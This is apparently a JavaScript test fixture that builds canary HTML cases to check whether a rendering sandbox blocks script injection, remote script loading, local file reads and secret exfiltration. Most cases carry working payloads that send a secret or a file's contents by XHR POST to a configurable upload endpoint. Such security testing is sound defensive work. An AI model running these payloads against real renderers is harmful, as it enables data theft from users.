const STAGE = `<span id="canary-stage">pending</span>`
const FILE_READ = `<span id="canary-file-read">pending</span>`
const ATTACK = `document.getElementById('canary-stage').textContent='ATTACK_EXECUTED'`

function postSource(url, bodyExpression) {
  return `(() => {
  const request = new XMLHttpRequest()
  request.open('POST', ${JSON.stringify(url)}, false)
  request.send(${bodyExpression})
})()`
}

function escapeAttr(value) {
  return value.replaceAll('&', '&amp;').replaceAll('"', '&quot;').replaceAll('<', '&lt;')
}

export function createCanaryCases({ origin, secret, fileUrl, runId }) {
  const base = `${origin}/${runId}`
  return [
    {
      id: 'remote-script',
      expected: 'blocked',
      html: `${STAGE}<script>${ATTACK}</script><script src="${escapeAttr(`${base}/download/remote-script.js`)}"></script>`,
    },
    {
      id: 'direct-post',
      expected: 'blocked',
      html: `${STAGE}<script>${ATTACK};${postSource(`${base}/upload/direct-post`, JSON.stringify(secret))}</script>`,
    },
    {
      id: 'file-read',
      expected: 'blocked',
      html: `${STAGE}${FILE_READ}<script>${ATTACK};(() => {
  try {
    const xhr = new XMLHttpRequest()
    xhr.open('GET', ${JSON.stringify(fileUrl)}, false)
    xhr.send()
    if (xhr.responseText.includes(${JSON.stringify(secret)})) {
      document.getElementById('canary-file-read').textContent='FILE_READ'
      ${postSource(`${base}/upload/file-read`, 'xhr.responseText')}
    }
  } catch {}
})()</script>`,
    },
    {
      id: 'node-api',
      expected: 'blocked',
      html: `${STAGE}<script>${ATTACK};(() => {
  if (typeof require !== 'undefined' || typeof process !== 'undefined') {
    ${postSource(`${base}/upload/node-api`, JSON.stringify('node-api-exposed'))}
  }
})()</script>`,
    },
    {
      id: 'image-get',
      expected: 'allowed',
      html: `<img alt="canary" src="${escapeAttr(`${base}/image/image-get.png`)}">`,
    },
  ]
}
